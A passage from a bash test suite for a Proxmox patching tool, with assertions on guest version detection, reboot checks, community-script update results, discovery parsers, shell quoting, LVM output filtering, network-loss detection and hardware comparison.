   "$(python3 -I -c 'import json,sys;d=json.load(open(sys.argv[1]));r=d["results"];print("|".join([r[0]["status"],r[0]["apps"].split("VERSION ")[1].rstrip("; "),r[1]["status"],str(d["counts"]["updated"]),str(d["counts"]["rolled-back"]),d["notices"][0]]))' "$PP_STATE_DIR/s.json")"
rm -f "$r" "$n"

echo "== helper_version (fallback to /root/.<repo>)"
hv=$(mktemp -d); mkdir -p "$hv/opt" "$hv/root"; printf '2.14.0\n' >"$hv/root/.homarr"
gsh() { local _id=$1 sc=$2; shift 2; ( cd "$hv" && bash -c "$sc" _ "${@/#\//$hv/}" ); }  # run locally, paths under $hv
HELPER_REPO=homarr-labs/homarr HELPER_VERSION_FILE=/opt/Homarr_version.txt; eq "old file gone -> /root/.homarr" "2.14.0" "$(helper_version 100)"
printf '1.17.0' >"$hv/opt/Homarr_version.txt"; eq "configured file wins" "1.17.0" "$(helper_version 100)"
HELPER_REPO=x/none HELPER_VERSION_FILE=/nope; eq "nothing found -> empty" "" "$(helper_version 100)"
unset -f gsh; . "$LIB/guests.sh"; rm -rf "$hv"

echo "== VM reboot check (kernel_reboot_needed)"
krn() { printf "$1" | kernel_reboot_needed; echo $?; }
eq "debian: newer kernel installed -> reboot" "0" "$(krn '@@uname 6.1.0-27-amd64\n@@boot 6.1.0-27-amd64\n@@boot 6.1.0-28-amd64\n@@mod 6.1.0-27-amd64\n@@mod 6.1.0-28-amd64\n')"
eq "debian: running the newest -> none" "1" "$(krn '@@uname 6.1.0-28-amd64\n@@boot 6.1.0-27-amd64\n@@boot 6.1.0-28-amd64\n@@mod 6.1.0-27-amd64\n@@mod 6.1.0-28-amd64\n')"
eq "debian: running a newer kernel than any file -> none" "1" "$(krn '@@uname 6.1.0-29-amd64\n@@boot 6.1.0-28-amd64\n@@mod 6.1.0-29-amd64\n')"
eq "alpine vmlinuz-lts, nothing changed -> none (was: every night)" "1" "$(krn '@@uname 6.6.58-0-lts\n@@boot lts\n@@mod 6.6.58-0-lts\n')"
eq "alpine vmlinuz-virt upgraded: running kernel's modules gone -> reboot" "0" "$(krn '@@uname 6.6.58-0-virt\n@@boot virt\n@@mod 6.6.60-0-virt\n')"
eq "arch vmlinuz-linux, nothing changed -> none" "1" "$(krn '@@uname 6.12.1-arch1-1\n@@boot linux\n@@mod 6.12.1-arch1-1\n')"
eq "no /lib/modules (monolithic kernel) -> none" "1" "$(krn '@@uname 6.6.58-0-lts\n@@boot lts\n')"
eq "reboot-required / needs-restarting -> reboot" "0" "$(krn 'reboot\n')"
eq "no output (agent gone) -> none" "1" "$(krn '')"

echo "== VM support (guest kind, agent, storages, qm guest exec unwrap)"
X=$PP_FIXTURES/qmexec
eq "kind/label/cli" "qemu VM qm | lxc CT pct" "$(g_kind 900) $(g_label 900) $(g_cli 900) | $(g_kind 103) $(g_label 103) $(g_cli 103)"
eq "all_guest_ids = CTs + VMs, sorted" "100 102 103 105 106 900 901 902" "$(all_guest_ids | paste -sd' ')"
ag() { g_agent_enabled "$1"; echo $?; }
eq "agent enabled: 1 / enabled=0 / enabled=1,.. / CT" "0 1 0 0" "$(ag 900) $(ag 901) $(ag 902) $(ag 103)"
eq "VM storages: scsi on 2 pools, cloud-init cdrom skipped" "local-lvm zfs1" "$(guest_storages 900 | paste -sd' ')"
eq "VM storages: ide2 none skipped, virtio0"  "local-lvm" "$(guest_storages 901 | paste -sd' ')"
eq "VM storages: efidisk + sata"              "local-lvm" "$(guest_storages 902 | paste -sd' ')"
u() { local o e r; o=$(qm_exec_unwrap <"$X/$1" 2>"$PP_STATE_DIR/err"); r=$?; e=$(cat "$PP_STATE_DIR/err"); printf '%s|%s|%s' "$o" "$e" "$r"; }
eq "unwrap: failing command keeps its exit code" "out|err|3" "$(u exit3.json)"
eq "unwrap: timeout (pid only) -> 124"           "||124" "$(u timeout.json)"
eq "unwrap: truncated output flagged"            "partial|[qm guest exec: output truncated by the agent]|0" "$(u truncated.json)"
eq "unwrap: no output fields"                    "||0" "$(u nooutput.json)"
eq "unwrap: garbage -> 125" "125" "$(echo 'Agent error: QEMU guest agent is not running' | qm_exec_unwrap 2>/dev/null; echo $?)"
PP_RESOLV_CONF=$PP_FIXTURES/resolv-vm.conf;      eq "dns guest: VM via static ipconfig0" "900" "$(dns_guests | paste -sd' ')"
PP_RESOLV_CONF=$PP_FIXTURES/resolv-vmagent.conf; eq "dns guest: DHCP VM via guest agent" "902" "$(dns_guests | paste -sd' ')"
PP_RESOLV_CONF=$PP_FIXTURES/resolv.conf
ORDER_LAST=""; eq "order: VM tagged patchpilot-last goes last" "103 100 900" "$(order_guests 900 103 100 | paste -sd' ')"
eq "VM name from name:" "vmdns" "$(g_name 900)"
eq "running_guest_ids (stubs: all running)" "100 102 103 105 106 900 901 902" "$(running_guest_ids | paste -sd' ')"

echo "== helper entrypoint (/usr/bin/update formats)"
eq "2026 format (SCRIPT_SLUG/UPDATE_SCRIPT_NAME)" "ct/homarr.sh"     "$(parse_update_entrypoint <"$PP_FIXTURES/helper/update-2026.txt")"
eq "legacy curl ct/<app>.sh"                      "ct/uptimekuma.sh" "$(parse_update_entrypoint <"$PP_FIXTURES/helper/update-legacy.txt")"
eq "UPDATE_SCRIPT_NAME wins over SCRIPT_SLUG"     "ct/b.sh" "$(printf 'export SCRIPT_SLUG="a"\nexport UPDATE_SCRIPT_NAME="b"\n' | parse_update_entrypoint)"
eq "no entrypoint -> empty"                       ""        "$(parse_update_entrypoint </dev/null)"

echo "== community script apps: what the script did, or why it did nothing"
eq "cooldown: a guest's own number of days counts, whoever came first in the run" "c3 c3|c14 c14|c3 c3|4 lookups" \
   "$( RUN_DIR=$(mktemp -d); gh_commit_before() { echo x >>"$RUN_DIR/n"; echo "c$2"; }
       for HELPER_COOLDOWN_DAYS in 3 14 3; do helper_cooldown_urls | sed -E 's#https://[^ ]*/##g' | tr '\n' '|'; done; echo "$(wc -l <"$RUN_DIR/n") lookups"; rm -rf "$RUN_DIR" )"
hs_t() { # version-after rc output [latest] [installed] [HELPER_SOURCE] -> "rc|changed|APP_LOG|notices"
    ( RUN_DIR=$(mktemp -d); PP_STATE_DIR=$RUN_DIR; APP_LOG="" APP_CHANGED=0 GL=CT DRY_RUN=0 HELPER_REPO=o/app HELPER_VERSION_FILE="" HELPER_SOURCE=${6:-cooldown} HELPER_REVIEW=0 HELPER_BREAKING=0 APP_MAJOR_GUARD=1
      echo "${5:-1.0.0}" >"$RUN_DIR/v"; A=$1 R=$2 O=$3 L=${4:-v1.1.0}
      gh_latest_tag() { echo "$L"; }; helper_cooldown_urls() { echo "https://r/ProxmoxVE/pve000 https://r/core/core00"; }; helper_version() { cat "$RUN_DIR/v"; }
      gsh() { case $2 in *"cat /usr/bin/update"*) echo 'export SCRIPT_SLUG="app"' ;; *) echo "$A" >"$RUN_DIR/v"; printf '%s\n' "$O"; return "$R" ;; esac; }
      app_step 102 beta helper apply >/dev/null 2>&1; r=$?
      printf '%s|%s|%s|%s' "$r" "$APP_CHANGED" "$APP_LOG" "$(sed 's/^- //' "$RUN_DIR/notices" 2>/dev/null)"; rm -rf "$RUN_DIR" )
}
HS_PIN=$'\r\033[K  \xe2\x9c\x94\xef\xb8\x8f  \033[1;92mNo update available: App (1.0.0) - update held back: each release is tested individually\033[m'
HS_OS=$'\n  \xe2\x9c\x96\xef\xb8\x8f  \033[01;31mContainer OS debian 12 does not match the recommended debian 13 \xe2\x80\x94 skipping update.\033[m\n  \xe2\x9c\x96\xef\xb8\x8f  \033[01;31mUpgrade the container OS to debian 13 first, then run this update again\033[m\n'
eq "helper app: updated"                         "0|1|helper: 1.0.0 -> 1.1.0; |"                       "$(hs_t 1.1.0 0 'Completed Successfully!')"
eq "helper app: updated with HELPER_SOURCE=upstream" "0|1|helper: 1.0.0 -> 1.1.0; |"                 "$(unset HR_INFO; hs_t 1.1.0 0 ok v1.1.0 1.0.0 upstream)"
eq "helper app: the script failed -> failed"     "1|0|helper update FAILED (rc=1, version 1.0.0); |"   "$(hs_t 1.0.0 1 'error')"
eq "helper app: held back by the project -> no failure, nothing to decide" \
   "0|0|helper: stays on 1.0.0, the community scripts hold v1.1.0 back; |"  "$(hs_t 1.0.0 0 "$HS_PIN")"
eq "helper app: older OS than the script wants -> no failure, a notice with the way out" \
   "0|0|helper: stays on 1.0.0, the community scripts did not install v1.1.0; |CT102 beta: o/app v1.1.0 is available, but the community scripts did not install it; it stays on 1.0.0. They said: Container OS debian 12 does not match the recommended debian 13 - skipping update. Upgrade the container OS to debian 13 first, then run this update again (pve-patchpilot release-upgrade 102 upgrades it, rehearsed first)" \
   "$(hs_t 1.0.0 0 "$HS_OS")"
eq "helper app: script gone -> nothing run, no failure" \
   "2|0|helper: ct/app.sh not downloaded, nothing changed; |CT102 beta: o/app v1.1.0 is available, but ct/app.sh of the community scripts is not there (any more), so they can't install it. Nothing was changed. Look: https://community-scripts.org/scripts/app" \
   "$(hs_t 1.0.0 90 $'curl: (22) The requested URL returned error: 404\npp-no-script')"
eq "helper app: script not downloaded -> tried again next time" \
   "2|0|CT102 beta: o/app v1.1.0 is available, but ct/app.sh of the community scripts could not be downloaded (network or GitHub). Nothing was changed; the next run tries again." \
   "$(hs_t 1.0.0 90 $'curl: (28) Connection timed out\npp-no-script' | cut -d'|' -f1,2,4)"
eq "helper app: the script's own exit 90 is a failure" "1|0" "$(hs_t 1.0.0 90 'unpacking failed' | cut -d'|' -f1-2)"
eq "helper app: newer than the newest release -> current, script not run" "0|0|helper: 2.1.0 current; |" "$(hs_t 9.9 1 x v1.9.5 2.1.0)"
eq "helper app: a beta gets the release"         "0|1|helper: 2.0.0-beta1 -> 2.0.0; |"                "$(hs_t 2.0.0 0 ok v2.0.0 2.0.0-beta1)"
eq "ver_ge: same, newer, older, not comparable"  "0 0 1 1 1" "$(for v in "v1.2 1.2" "1.10.0 1.9.9" "1.9.9 1.10.0" "2.0.0-beta1 2.0.0" "2.0.0 abc"; do ver_ge $v; echo $?; done | paste -sd' ')"
eq "helper_said: errors first"                   "Script disabled. Broken upstream"  "$(printf 'Checking\n  \xe2\x9c\x96\xef\xb8\x8f  Script disabled.\n  \xe2\x9c\x96\xef\xb8\x8f  Broken upstream\n  More info: x\n' | helper_said)"
eq "helper_said: no error -> the last line"      "Nothing to do"   "$(printf 'Checking\r\n\n  Nothing to do  \r\n\n' | helper_said)"
eq "helper_said: no output"                      "(nothing)"       "$(printf '\n' | helper_said)"
eq "helper_said: long texts are cut"             "400"             "$(printf 'x%.0s' $(seq 900) | helper_said | tr -d '\n' | wc -c)"

# shellcheck disable=SC1090
. "$LIB/discover.sh"   # functions only
D=$PP_FIXTURES/discover
echo "== discover parsers"
eq "listeners webapp (loopback/22/25 skipped, dedup v4/v6)" "3000 next-server|3001 next-server|7575 nginx" "$(parse_listeners <"$D/ss-webapp.txt" | paste -sd'|')"
eq "listeners pihole"   "53 pihole-FTL|80 pihole-FTL|443 pihole-FTL" "$(parse_listeners <"$D/ss-pihole.txt" | paste -sd'|')"
eq "listeners docker host (127.0.0.53%lo skipped)" "2283 docker-proxy|3000 docker-proxy|8080 docker-proxy|8081 docker-proxy|27017 docker-proxy" "$(parse_listeners <"$D/ss-docker.txt" | paste -sd'|')"
eq "listeners: LLMNR/rpcbind skipped" "8080 app" "$(parse_listeners <"$D/ss-vm.txt" | paste -sd'|')"
eq "docker ports -> container + project" "2283 app_server app|3000 dash app|8081 old-admin old|9000 loose -" "$(parse_docker_ports <"$D/docker-ps.txt" | paste -sd'|')"
eq "gh_release_of"      "uptime-kuma louislam/uptime-kuma" "$(printf '  if check_for_gh_release "uptime-kuma" "louislam/uptime-kuma"; then\n  check_for_gh_release "x" "y/z"\n' | gh_release_of)"
eq "compose-ls (first config file)" "app /opt/app/docker-compose.yml running(5)|old /opt/old/compose.yaml running(3)" "$(dpy compose-ls <"$D/compose-ls.json" | tr '\t' ' ' | paste -sd'|')"
eq "compose-ls garbage -> nothing" "" "$(echo 'not json' | dpy compose-ls)"
eq "pins: .env value, default, quotes, commented env ignored" \
   "IMMICH_VERSION v3.4.2 ghcr.io/immich-app/immich-server semver|IMMICH_VERSION v3.4.2 ghcr.io/immich-app/immich-machine-learning semver|WIDGET_TAG 1.2.3 ghcr.io/acme/widget-server semver|SIDE_TAG latest registry.local:5000/team/side floating" \
   "$(dpy pins "$D/compose.yml" "$D/env" | tr '\t' ' ' | paste -sd'|')"
eq "ghcr-repo strips -server" "acme/widget" "$(dpy ghcr-repo ghcr.io/acme/widget-server)"
eq "ghcr-repo non-ghcr -> nothing" "" "$(dpy ghcr-repo docker.io/library/nginx)"
eq "url_for default ports"  "http://{ip}/admin/|https://{ip}/|http://{ip}:8080/" "$(url_for http 80 /admin/)|$(url_for https 443 /)|$(url_for http 8080 /)"
eq "q quoting"              "\"a b\"|'x|\"ok\":true'" "$(q 'a b')|$(q 'x|"ok":true')"
eq "q: \$ \` \\ get single quotes" "'cost \$5'|'a\`b\`'|'c\\d'|\"plain\"" "$(q 'cost $5')|$(q 'a`b`')|$(q 'c\d')|$(q plain)"
eq "q output survives bash" 'cost $5|a`b`|c\d' "$(x=(); eval "x=($(q 'cost $5') $(q 'a`b`') $(q 'c\d'))"; IFS='|'; echo "${x[*]}")"
eq "health presets"         '/v1/health|"healthy":true + /admin/| + /| + /api/server/ping|pong' "$(health_preset ntfy 80) + $(health_preset pihole-FTL 80) + $(health_preset nginx 7575) + $(health_preset immich_server 2283)"

echo "== LVM warning noise + thin provisioning report"
LVMOUT='  WARNING: You have not turned on protection against thin pools running out of space.
  WARNING: Set activation/thin_pool_autoextend_threshold below 100 to trigger automatic extension of thin pools before they get full.
  Logical volume "snap_vm-102-disk-0_patchpilot-20261130-0335" created.
  WARNING: Sum of all thin volume sizes (1.78 TiB) exceeds the size of thin pool pve/data and the size of whole volume group (<952.87 GiB).
  WARNING: Thin pool pve-data-tpool is out of space.'
eq "noise filter keeps the rest" '  Logical volume "snap_vm-102-disk-0_patchpilot-20261130-0335" created.
  WARNING: Thin pool pve-data-tpool is out of space.' "$(lvm_noise_filter <<<"$LVMOUT")"
eq "noise filter, empty input rc 0" "0" "$(lvm_noise_filter </dev/null; echo $?)"
lq() { printf '%s\n' "$LVMOUT"; return "$1"; }
eq "lvm_quiet keeps rc + filters to stderr" "3|2" "$( (lvm_quiet lq 3 2>"$PP_STATE_DIR/lq.err" >/dev/null); echo "$?|$(wc -l <"$PP_STATE_DIR/lq.err")")"
eq "lvm_quiet stdout empty" "" "$(lvm_quiet lq 0 2>/dev/null)"
PROV='P|pve|data|876395626496|66.58
V|pve|data|876395626496
V|pve||8589934592
V|pve|data|1084257943552
P|ssd|tp|107374182400|10.00
V|ssd||5368709120'
eq "provision report" "thin pool pve/data: 1.78 TiB provisioned on 816.21 GiB (2.2x), data 66.58%
thin pool ssd/tp: 0.00 B provisioned on 100.00 GiB (0.0x), data 10.00%" "$(thin_provision_calc <<<"$PROV")"
eq "provision report: no pools, no output" "" "$(thin_provision_calc <<<'V|pve||1024')"
eq "provision report: zero-size pool skipped" "" "$(thin_provision_calc <<<'P|x|y|0|1')"

echo "== notification backends"
nb() { ( NTFY_URL=$1 WEBHOOK_URL=$2 NOTIFY_BACKENDS=$3 PP_PVE_NOTIFY_PM=$4 PP_SENDMAIL=${5:-/nonexistent/sendmail} notify_backends | paste -sd' ' ); }
eq "auto: no PVE::Notify but a sendmail (Backup Server / Mail Gateway) -> mail" "mail" "$(nb "" "" auto /nonexistent true)"
eq "auto: PVE::Notify wins over sendmail" "pve" "$(nb "" "" auto /dev/null true)"
eq "mail_message: To, Subject, high priority, body" "To: root ops@x|Subject: pbs host: reboot OK|X-Priority: 1|line 1" \
   "$(mail_message "pbs host: reboot OK" high $'line 1\nline 2' "root ops@x" | grep -E '^(To|Subject|X-Priority):|^line 1' | paste -sd'|')"
eq "mail_message: default priority has no X-Priority" "0" "$(mail_message T default b root | grep -c '^X-Priority')"
eq "product_info: tag, package, repo, services per product" \
   "pve pve-manager pve|pbs proxmox-backup-server pbs|pmg pmg-api pmg|proxmox-backup proxmox-backup-proxy|host" \
   "$(for p in pve pbs pmg; do printf '%s %s %s|' "$(product_info tag $p)" "$(product_info pkg $p)" "$(product_info repo $p)"; done)$(product_info services pbs)|$(product_info tag none)"
eq "product_info: a Mail Gateway's Postfix is postfix.service (Debian 13), not the old postfix@-" \
   "pmgproxy pmgdaemon pmgpolicy pmg-smtp-filter postfix" "$(product_info services pmg)"
eq "services_down: only the ones that are not active" "pmgpolicy postfix" \
   "$(PRODUCT=pmg; systemctl() { case ${*: -1} in postfix|pmgpolicy) return 3 ;; esac; }; services_down | paste -sd' ')"
. "$LIB/hostchecks.sh"
hcx() { ( hc_one() { echo "$1" >>"$HL"; case $1 in bad*) return 1 ;; late*) [ "$(grep -cx "$1" "$HL")" -ge 3 ] ;; esac; }; sleep() { :; }
    HL=$(mktemp); HOST_CHECK_WAIT=$1; b=$2; shift 2; HOST_CHECKS=("$@"); hc_after "$b"
    printf 'lost=%s still=%s' "$(printf %s "$HC_LOST" | paste -sd,)" "$(printf %s "$HC_STILL" | paste -sd,)"; rm -f "$HL" ) }
eq "host checks: fine, lost, and one that failed before too" "lost=bad:1 still=bad:2" "$(hcx 0 "$(hc_id bad:2)" ok:1 bad:1 bad:2)"
eq "host checks: one that recovers in time isn't lost" "lost= still=" "$(hcx 60 "" late:1)"
eq "host checks: none set" "lost= still=" "$(hcx 0 "")"
eq "hc_ids: one per failing spec, nothing for none" "$(hc_id "cmd:a 'b' \$c") $(hc_id x)|" "$(printf '%s\n' "cmd:a 'b' \$c" x | hc_ids)|$(hc_ids <<<"")"
hcp() { ( own=$2; PP_CONF_DIR=$(mktemp -d); : >"$PP_CONF_DIR/pve-patchpilot.conf"; chmod "$1" "$PP_CONF_DIR/pve-patchpilot.conf"
    stat() { command stat "$@" | sed "s/^[0-9]* /$own /"; }; hc_one "$3" && echo pass || echo "fail${HC_WHY:+ (${HC_WHY%%:*})}"; rm -rf "$PP_CONF_DIR" ) }
eq "hc_one cmd: exit code; refused when others can write the config, or it isn't root's" "pass|fail|fail (not run)|fail (not run)" \
   "$(hcp 600 0 'cmd:true')|$(hcp 644 0 'cmd:exit 3')|$(hcp 664 0 'cmd:true')|$(hcp 600 1000 'cmd:true')"
eq "hc_one mount: a mount, a plain folder, nothing there; unknown kind" "pass|fail|fail|fail (unknown kind (mount)" \
   "$(hcp 600 0 mount:/proc)|$(hcp 600 0 mount:/etc)|$(hcp 600 0 mount:/nonexistent)|$(hcp 600 0 guest:x)"
. "$LIB/hostnet.sh"
NF=$(mktemp -d); mkdir -p "$NF"/{enp1s0,enp2s0}/device "$NF"/{vmbr0,vmbr1,vmbr0.10,bond0,veth100i0}   # a fake /sys/class/net
echo 1 >"$NF/enp1s0/carrier"; echo 0 >"$NF/enp2s0/carrier"; echo 1 >"$NF/veth100i0/carrier"
ln -s ../enp1s0 "$NF/vmbr0/lower_enp1s0"; ln -s ../veth100i0 "$NF/vmbr0/lower_veth100i0"; ln -s ../vmbr0 "$NF/vmbr0.10/lower_vmbr0"
ln -s ../enp1s0 "$NF/bond0/lower_enp1s0"; ln -s ../enp2s0 "$NF/bond0/lower_enp2s0"; ln -s ../veth100i0 "$NF/vmbr1/lower_veth100i0"
R="default via 192.0.2.1 dev vmbr0 proto kernel onlink "
# net_t COMMAND...: with the default routes R4 and R6, and UP = the routers that answer (from the LATE-th question on)
net_t() { ( NET_SYS=${SYS:-$NF} NET_PAUSE=0 asked=0; ping() { return 1; }
    ip() { case "$*" in "-4 -o route show default") printf '%s' "${R4:-}" ;; "-6 -o route show default") printf '%s' "${R6:-}" ;;
        "neigh replace "*) asked=$((asked + 1)); echo "$asked" >"$NF/.asked" ;;
        "neigh show to "*) if [[ " ${UP:-} " == *" $4 "* ]] && [ "$(cat "$NF/.asked" 2>/dev/null || echo 0)" -ge "${LATE:-1}" ]; then echo "$4 dev $6 lladdr 02:00:00:00:00:01 ${NUD:-REACHABLE}"; else echo "$4 dev $6 FAILED"; fi ;; esac; }
    rm -f "$NF/.asked"; "$@" ); }
net_b() { net_before && echo "$NET_BEFORE" || echo "no: $NET_WHY"; }
net_a() { net_after "$1" && echo fine || echo "lost: $NET_WHY"; }
eq "net_routers: a plain route, one with two routers, the preferred of two, over IPv6, without a router, none" \
   "192.0.2.1 vmbr0|192.0.2.1 vmbr0,192.0.2.2 vmbr1|192.0.2.1 vmbr0|fe80::1 vmbr0||" \
   "$(R4=$R net_t net_routers 4)|$(R4=$'default proto static metric 100 \\\tnexthop via 192.0.2.1 dev vmbr0 weight 1 \\\tnexthop via 192.0.2.2 dev vmbr1 weight 1 ' net_t net_routers 4 | paste -sd,)|$(
      R4=$R$'\n''default via 192.0.2.9 dev vmbr1 metric 50 ' net_t net_routers 4)|$(R4='default via inet6 fe80::1 dev vmbr0 ' net_t net_routers 4)|$(R4='default dev ppp0 scope link ' net_t net_routers 4)|$(net_t net_routers 4)"
eq "net_cards: of a bridge (not its guests' ports), a VLAN, a bond with one dead link, itself, a bridge without a card" "enp1s0|enp1s0|enp1s0|enp1s0|" \
   "$(net_t net_cards vmbr0)|$(net_t net_cards vmbr0.10)|$(net_t net_cards bond0 | paste -sd,)|$(net_t net_cards enp1s0)|$(net_t net_cards vmbr1)"
eq "net_before: the router and the cards; IPv6 without an IPv4 route" "4 192.0.2.1 vmbr0 02:00:00:00:00:01 enp1s0 / enp1s0 enp2s0|6 fe80::1 vmbr0 02:00:00:00:00:01 enp1s0 / enp1s0 enp2s0" \
   "$(R4=$R UP=192.0.2.1 net_t net_b)|$(R6="default via fe80::1 dev vmbr0 proto ra metric 1024 " UP=fe80::1 net_t net_b)"
eq "net_before: nothing to compare with: no answer, no route, switched off" "no: no answer from the router 192.0.2.1 (vmbr0)|no: no default route|no: switched off (HOST_NET_WAIT=0)" \
   "$(R4=$R net_t net_b)|$(net_t net_b)|$(HOST_NET_WAIT=0 R4=$R UP=192.0.2.1 net_t net_b)"
eq "net_answers: an address set by hand is pinged, not believed" "no: no answer from the router 192.0.2.1 (vmbr0)" "$(R4=$R UP=192.0.2.1 NUD=PERMANENT net_t net_b)"
B="4 192.0.2.1 vmbr0 02:00:00:00:00:01 enp1s0 / enp1s0 enp2s0"
eq "net_after: the router answers; only later; it has another address now" "fine|fine|fine" \
   "$(HOST_NET_WAIT=0 R4=$R UP=192.0.2.1 net_t net_a "$B")|$(HOST_NET_WAIT=60 LATE=35 R4=$R UP=192.0.2.1 net_t net_a "$B")|$(HOST_NET_WAIT=0 R4="default via 192.0.2.7 dev vmbr0 " UP=192.0.2.7 net_t net_a "$B")"
eq "net_after: no answer; no route any more" "lost: no answer from the router 192.0.2.1 (vmbr0)|lost: no default route" "$(HOST_NET_WAIT=0 R4=$R net_t net_a "$B")|$(HOST_NET_WAIT=0 net_t net_a "$B")"
G=$(mktemp -d); mkdir -p "$G"/enp1s0/device "$G/vmbr0"; echo 0 >"$G/enp1s0/carrier"; ln -s ../enp1s0 "$G/vmbr0/lower_enp1s0"
eq "net_after: the router is a guest and answers, but the cable side is dead" "lost: no network card with a link under vmbr0, network card enp1s0 has no link" \
   "$(SYS=$G HOST_NET_WAIT=0 R4=$R UP=192.0.2.1 net_t net_a "$B")"
eq "net_after: no card had a link before: not asked for" "fine" "$(SYS=$G HOST_NET_WAIT=0 R4=$R UP=192.0.2.1 net_t net_a "4 192.0.2.1 vmbr0 -  / enp1s0")"
rm -r "$G/enp1s0" "$G/vmbr0/lower_enp1s0"; mkdir -p "$G/enp9s0/device"
W=$(SYS=$G HOST_NET_WAIT=0 R4=$R net_t net_a "$B"); W=${W#lost: }
eq "net_after: the card has another name" "no answer from the router 192.0.2.1 (vmbr0), network card enp1s0 is gone, new network card: enp9s0" "$W"
eq "the reason of a lost network survives the note on the EFI partition" "no network: $W" \
   "$( ( eval "$(sed -n '/^kv() {/,/^}/p' "$LIB/host.sh")"; f=$(mktemp); kv "$f" "REASON=no network: $W"; conf_load marker "$f"; rm -f "$f"; printf %s "$REASON" ) )"
net_g() { ( g_cfg() { case $1 in 101) echo "net0: name=eth0,bridge=vmbr0,hwaddr=02:00:00:00:00:02,type=veth" ;; 102) echo "net0: virtio=02:00:00:00:00:0A,bridge=vmbr0" ;; esac; }; net_guest "$@" ); }
eq "net_guest: the router is one of the guests, none of them, has no known address; no guests" "102|||" \
   "$(net_g "4 192.0.2.1 vmbr0 02:00:00:00:00:0a enp1s0 / enp1s0" 101 102)|$(net_g "$B" 101 102)|$(net_g "4 192.0.2.1 vmbr0 -  / enp1s0" 101 102)|$(net_g "$B")"
net_v() { ( command() { [ "$2" = "$TOOL" ]; }; net_verdict "$1" "$B" ) | paste -sd'|'; }
eq "net_verdict: works again after the rollback; the names can be pinned" \
   "The router answers again: the update had broken the network.|The network card had another name after it. Pin the names before the next update: proxmox-network-interface-pinning generate" \
   "$(TOOL=proxmox-network-interface-pinning HOST_NET_WAIT=0 R4=$R UP=192.0.2.1 net_t net_v "no network: $W")"
eq "net_verdict: no other name: no advice about names; still no network: not the update" \
   "The router answers again: the update had broken the network.|Still no network (no answer from the router 192.0.2.1 (vmbr0)), so the update may not be the cause: look at the router, the switch and the cable." \
   "$(TOOL=pve-network-interface-pinning HOST_NET_WAIT=0 R4=$R UP=192.0.2.1 net_t net_v "no network: no default route")|$(TOOL="" HOST_NET_WAIT=0 R4=$R net_t net_v "no network: $W")"
eq "check after a reboot: the network after the guests (the router can be one), before the admin's own checks" "guests_start net_after hc_after" \
   "$(sed -n '/^        guests_start "/,/POSTBOOT bad/p' "$LIB/host.sh" | grep -oE 'guests_start "|net_after "|hc_after "' | tr -d ' "' | paste -sd' ')"
rm -rf "$NF" "$G"; unset -f net_t net_b net_a net_v net_g; unset R B W G
. "$LIB/hosthw.sh"
HR=$(mktemp -d)   # a fake /: hw_pci ADDRESS CLASS VENDOR DEVICE [DRIVER], hw_disk NAME MODEL SECTORS [BUS], hw_usb PORT VENDOR PRODUCT NAME
hw_pci() { local d=$HR/sys/bus/pci/devices/$1; mkdir -p "$d" "$HR/drivers/${5:-none}"; echo "0x${2}00" >"$d/class"; echo "0x$3" >"$d/vendor"; echo "0x$4" >"$d/device"; rm -f "$d/driver"; [ -z "${5:-}" ] || ln -s "$HR/drivers/$5" "$d/driver"; }
hw_disk() { local d=$HR/sys/devices/${4:-pci0}/$1; mkdir -p "$d/device" "$HR/sys/block"; echo "$2" >"$d/device/model"; echo "$3" >"$d/size"; echo 0 >"$d/removable"; ln -s "$d" "$HR/sys/block/$1"; }
hw_usb() { local d=$HR/sys/bus/usb/devices/$1; mkdir -p "$d"; echo "$2" >"$d/idVendor"; echo "$3" >"$d/idProduct"; echo "$4" >"$d/product"; echo 00 >"$d/bDeviceClass"; }
hw_all() { rm -rf "${HR:?}"/*; mkdir -p "$HR/dev/dri" "$HR/etc/modprobe.d"; : >"$HR/dev/dri/renderD128"; : >"$HR/dev/ttyUSB0"
    hw_pci 0000:00:14.0 0c05 8086 a0a3 i801_smbus; hw_pci 0000:01:00.0 0200 10ec 8125 r8169; hw_pci 0000:02:00.0 0200 8086 1521 igb; hw_pci 0000:02:00.1 0200 8086 1521 igb
    hw_pci 0000:03:00.0 0300 10de 2882 nvidia; hw_pci 0000:04:00.0 0403 8086 a0c8 snd_hda_intel; hw_pci 0000:05:00.0 0107 1000 0072 vfio-pci
    hw_disk nvme0n1 "Example SSD" 2000000000; hw_disk sda "O'Disk" 8000000000; hw_disk sdb "Stick" 60000000 usb1; hw_disk zd0 x 100
    hw_usb 1-2 1a86 7523 "Zigbee stick"; hw_usb 1-3 04a9 1234 Printer; }
hw_py() { python3 -I "$LIB/hosthw.py" "$@"; }
HG=$'CT101\tdev0: gid=104,path=/dev/dri/renderD128\nCT101\tnet0: name=eth0\nCT102\tlxc.mount.entry: /dev/ttyUSB0 dev/ttyUSB0 none bind,optional\nCT102\tlxc.mount.entry: /dev/bus/usb/001/004 x none bind\nVM103\tusb0: host=1A86:7523,usb3=1'
# hw_c CHANGE [GUEST...] -> what the comparison says after that change
hw_c() { local c=$1; shift; hw_all; hw_py list "$HR" <<<"$HG" >"$HR/b"; eval "$c"; hw_py list "$HR" </dev/null >"$HR/n"; HW_ROOT=$HR python3 -c 'import runpy,sys; sys.argv=sys.argv[1:]; runpy.run_path(sys.argv[0], run_name="__main__")' "$LIB/hosthw.py" compare "$HR/b" "$HR/n" "$@" | tr '\t' ' ' | paste -sd'|'; }
hw_all; hw_py list "$HR" <<<"$HG" >"$HR/b"
eq "hardware: what is listed (no zvol, no numbered USB path)" "6 devices, 3 disks, 2 on USB, 3 used by guests" "$(hw_py count "$HR/b")"
eq "hardware: the maker's short name" "AMD Intel " "$(python3 - "$LIB" <<<'import sys; sys.path.insert(0, sys.argv[1]); sys.dont_write_bytecode = True
import hosthw as h; print(h.maker("Advanced Micro Devices, Inc. [AMD]"), h.maker("Intel Corporation"), h.maker(""))')"
eq "hardware: nothing changed; other addresses, names and drivers are no loss" "|" \
   "$(hw_c :)|$(hw_c 'mv $HR/sys/bus/pci/devices/0000:01:00.0 $HR/sys/bus/pci/devices/0000:09:00.0; mv $HR/sys/block/sda $HR/sys/block/sdc; hw_pci 0000:03:00.0 0300 10de 2882 nova; mv $HR/sys/bus/usb/devices/1-2 $HR/sys/bus/usb/devices/3-1')"
eq "hardware: a network card is gone; one port of two; a driver is gone" \
   "lost PCI device 10ec:8125 is gone/lost PCI device 8086:1521 is gone/lost PCI device 10de:2882 has no driver any more (before: nvidia)" \
